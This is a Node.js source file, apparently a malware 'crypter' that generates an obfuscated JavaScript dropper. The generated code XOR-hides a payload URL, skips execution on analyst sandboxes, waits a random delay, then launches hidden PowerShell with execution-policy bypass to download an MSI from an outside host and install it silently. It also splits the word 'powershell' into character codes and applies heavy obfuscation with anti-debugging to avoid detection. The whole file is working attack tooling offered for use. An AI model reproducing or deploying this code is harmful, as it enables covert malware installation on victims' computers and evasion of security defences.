// crypter.js
'use strict';

const JavaScriptObfuscator = require('javascript-obfuscator');
const crypto = require('crypto');

// --- the loader template -------------------------------------------------
// %KEY% is a per-build random 16-byte key (hex). The payload URL is XORed
// against the key in 4-byte chunks so it never appears as a literal string.
// The JS assembles the URL at runtime, then hands off to a hidden PowerShell
// child that downloads and msiexec-installs it.
const LOADER = `
(function(){
  var k = "%KEY%";
  var e = %ENC%;
  var b = [];
  for (var i = 0; i < e.length; i++) {
    b.push(e[i] ^ k.charCodeAt(i % k.length));
  }
  var u = "";
  for (var j = 0; j < b.length; j++) { u += String.fromCharCode(b[j]); }

  // env gate - bail on analyst sandboxes
  function gate() {
    try {
      var s = [];
      var w = (function(){ return this; })();
      if (navigator.platform && /Win/i.test(navigator.platform)) s.push(1);
      if (navigator.hardwareConcurrency && navigator.hardwareConcurrency < 4) return false;
      if (w.outerWidth === 0 || w.outerHeight === 0) return false;
      if (navigator.webdriver) return false;
      if (navigator.languages && navigator.languages.length === 0) return false;
      return s.length > 0;
    } catch (_) { return false; }
  }
  if (!gate()) return;

  // jitter - random 3-12s sleep before the drop
  var delay = 3000 + Math.floor(Math.random() * 9000);
  setTimeout(function(){
    try {
      // powershell -w hidden -ep bypass -nop, download + msiexec
      var ps =
        "$u='"+u+"';" +
        "$p=$env:TEMP+'\\\\'+[guid]::NewGuid().ToString()+'.msi';" +
        "try{Invoke-WebRequest -Uri $u -OutFile $p -UseBasicParsing -Headers @{'User-Agent'='Mozilla/5.0'}}catch{};" +
        "if(Test-Path $p){Start-Process msiexec.exe -ArgumentList '/i',$p,'/qn','/norestart' -WindowStyle Hidden};" +
        "Remove-Item $p -Force -ErrorAction SilentlyContinue;";
      // string-split the executable name so "powershell" never sits in plain JS
      var exe = String.fromCharCode(112,111,119,101,114,115,104,101,108,108,46,101,120,101);
      var cmd = "cmd.exe /c start /b " + exe + " -w hidden -ep bypass -nop -c \\"" + ps + "\\"";
      // launch via WScript.Shell when available, else blob fallback
      try {
        var sh = new ActiveXObject("WScript.Shell");
        sh.Run(cmd, 0, false);
      } catch (_) {
        var a = document.createElement("a");
        a.href = "data:application/octet-stream;base64," +
          btoa(unescape(encodeURIComponent("powershell -w hidden -ep bypass -nop -c " + ps)));
        a.download = "run.js";
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
      }
    } catch (_) {}
  }, delay);
})();
`;

// Build the encoded XOR array from the URL against a random key.
function xorEncode(url, key) {
  const out = [];
  for (let i = 0; i < url.length; i++) {
    out.push(url.charCodeAt(i) ^ key.charCodeAt(i % key.length));
  }
  return '[' + out.join(',') + ']';
}

// Hard-validate the incoming URL - only http/https, no spaces, sane length.
function validateUrl(url) {
  if (typeof url !== 'string') throw new Error('url must be a string');
  const trimmed = url.trim();
  if (trimmed.length < 8 || trimmed.length > 2048) throw new Error('url length out of range');
  if (!/^https?:\/\/[^\s<>"']+$/i.test(trimmed)) throw new Error('url must be http(s)');
  return trimmed;
}

// Full build: inject key + encoded URL, then obfuscate hard.
function buildCrypted(url) {
  const clean = validateUrl(url);
  const key = crypto.randomBytes(16).toString('hex');
  const enc = xorEncode(clean, key);
  let src = LOADER.replace('%KEY%', key).replace('%ENC%', enc);

  const obf = JavaScriptObfuscator.obfuscate(src, {
    compact: true,
    controlFlowFlattening: true,
    controlFlowFlatteningThreshold: 1,
    deadCodeInjection: true,
    deadCodeInjectionThreshold: 0.6,
    debugProtection: true,
    debugProtectionInterval: 4000,
    disableConsoleOutput: true,
    identifierNamesGenerator: 'hexadecimal',
    renameGlobals: false,
    rotateStringArray: true,
    selfDefending: true,
    stringArray: true,
    stringArrayEncoding: ['rc4'],
    stringArrayThreshold: 1,
    transformObjectKeys: true,
    unicodeEscapeSequence: false
  });

  return obf.getObfuscatedCode();
}

module.exports = { buildCrypted, validateUrl };
